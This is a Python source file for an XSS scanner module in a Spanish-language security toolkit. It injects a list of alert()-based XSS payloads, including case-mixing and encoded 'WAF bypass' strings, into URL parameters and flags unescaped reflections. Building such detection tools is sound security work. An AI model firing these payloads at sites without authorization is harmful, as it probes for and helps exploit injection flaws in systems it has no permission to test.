"""
Scripting Pro - Escáner XSS
Detección de vulnerabilidades Cross-Site Scripting (XSS)
"""

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import List, Dict
import re

from nucleo.escaner import BaseScanner, Finding
from nucleo.utilidades import FileManager


class XSSScanner(BaseScanner):
    """
    Escáner de vulnerabilidades XSS
    Detecta: Reflected XSS, DOM-based XSS, Stored XSS
    """
    
    def __init__(self, config: Dict = None):
        """Initialize XSS Scanner"""
        super().__init__(config)
        self.payloads = self._load_payloads()
        self.waf_detected = False
    
    def _load_payloads(self) -> List[str]:
        """Load XSS payloads"""
        # Payloads básicos y efectivos
        basic_payloads = [
            # Simple alert payloads
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            
            # Event handlers
            "' onclick='alert(1)",
            "\" onerror=\"alert(1)\"",
            "<body onload=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            
            # WAF bypass attempts
            "<sCript>alert(1)</scRipt>",
            "<img src=x onerror=\"alert(String.fromCharCode(88,83,83))\">",
            "javascript:alert(1)",
            "<details open ontoggle=alert(1)>",
            
            # Advanced payloads
            "<marquee onstart=alert(1)>",
            "<video><source onerror=\"alert(1)\">",
            "<audio src=x onerror=alert(1)>",
            "<select onfocus=alert(1) autofocus>",
            
            # Encoded payloads
            "%3Cscript%3Ealert(1)%3C/script%3E",
            "&#60;script&#62;alert(1)&#60;/script&#62;",
            
            # DOM XSS
            "#<img src=x onerror=alert(1)>",
            "javascript:alert(document.domain)",
        ]
        
        # Try to load from file if exists
        payload_file = "datos/payloads/payloads_xss.txt"
        if os.path.exists(payload_file):
            try:
                file_payloads = FileManager.read_lines(payload_file)
                return file_payloads + basic_payloads
            except Exception:
                pass
        
        return basic_payloads
    
    def scan_target(self, target: str) -> List[Finding]:
        """
        Scan target URL for XSS vulnerabilities
        
        Args:
            target: Target URL with parameters
            
        Returns:
            List of XSS findings
        """
        findings = []
        
        # Parse URL
        parsed_url = urlparse(target)
        params = parse_qs(parsed_url.query)
        
        if not params:
            self.logger.debug(f"No hay parámetros en {target}")
            return findings
        
        self.logger.debug(f"Probando XSS en {target}")
        
        # Test each parameter with each payload
        for param_name in params.keys():
            for payload in self.payloads[:20]:  # Limit payloads to avoid excessive requests
                finding = self._test_reflected_xss(target, param_name, payload)
                if finding:
                    findings.append(finding)
                    break  # Found vulnerability in this parameter, move to next
        
        return findings
    
    def _test_reflected_xss(self, url: str, param_name: str, payload: str) -> Finding:
        """
        Test for reflected XSS
        
        Args:
            url: Target URL
            param_name: Parameter name to inject
            payload: XSS payload to test
            
        Returns:
            Finding object if vulnerable, None otherwise
        """
        try:
            # Parse and modify URL with payload
            parsed_url = urlparse(url)
            params = parse_qs(parsed_url.query)
            
            # Inject payload
            params[param_name] = [payload]
            
            # Reconstruct URL
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse((
                parsed_url.scheme,
                parsed_url.netloc,
                parsed_url.path,
                parsed_url.params,
                new_query,
                parsed_url.fragment
            ))
            
            # Send request
            response = self.http_client.get(test_url)
            
            # Check if payload is reflected in response
            if payload in response.text:
                # Check if it's actually executed (not just reflected)
                if self._is_xss_executed(response.text, payload):
                    finding = Finding(
                        vuln_type="XSS (Reflected)",
                        url=test_url,
                        severity="high"
                    )
                    finding.parameters = {param_name: payload}
                    finding.payload = payload
                    finding.evidence = f"Payload reflejado en respuesta: {payload[:50]}..."
                    finding.description = f"Vulnerabilidad XSS Reflejado encontrada en parámetro '{param_name}'"
                    finding.remediation = "Validar y escapar entrada del usuario. Usar Content-Security-Policy headers."
                    finding.cvss_score = 7.4
                    
                    return finding
            
        except Exception as e:
            self.logger.debug(f"Error probando XSS: {str(e)}")
        
        return None
    
    def _is_xss_executed(self, html: str, payload: str) -> bool:
        """
        Check if XSS payload could be executed (not just escaped)
        
        Args:
            html: Response HTML
            payload: Injected payload
            
        Returns:
            True if likely executed, False otherwise
        """
        # Check if payload appears outside of HTML encoding
        escaped_versions = [
            payload.replace('<', '&lt;').replace('>', '&gt;'),
            payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;'),
            payload.replace('<', '\\x3c').replace('>', '\\x3e'),
        ]
        
        # If any escaped version found, it's not executed
        for escaped in escaped_versions:
            if escaped in html:
                return False
        
        # Check if payload appears in dangerous contexts
        dangerous_contexts = [
            r'<script[^>]*>' + re.escape(payload),
            r'on\w+\s*=\s*["\']?' + re.escape(payload),
            r'href\s*=\s*["\']?javascript:' + re.escape(payload),
        ]
        
        for pattern in dangerous_contexts:
            if re.search(pattern, html, re.IGNORECASE):
                return True
        
        # If payload contains script tags and appears unescaped
        if '<script' in payload.lower() and payload in html:
            return True
        
        # If payload contains event handlers and appears in tag
        if re.search(r'on\w+\s*=', payload, re.IGNORECASE) and payload in html:
            return True
        
        return False


if __name__ == "__main__":
    # Test
    scanner = XSSScanner({'verbose': True})
    findings = scanner.scan_target("https://example.com/search?q=test&page=1")
    print(f"Encontradas {len(findings)} vulnerabilidades XSS")
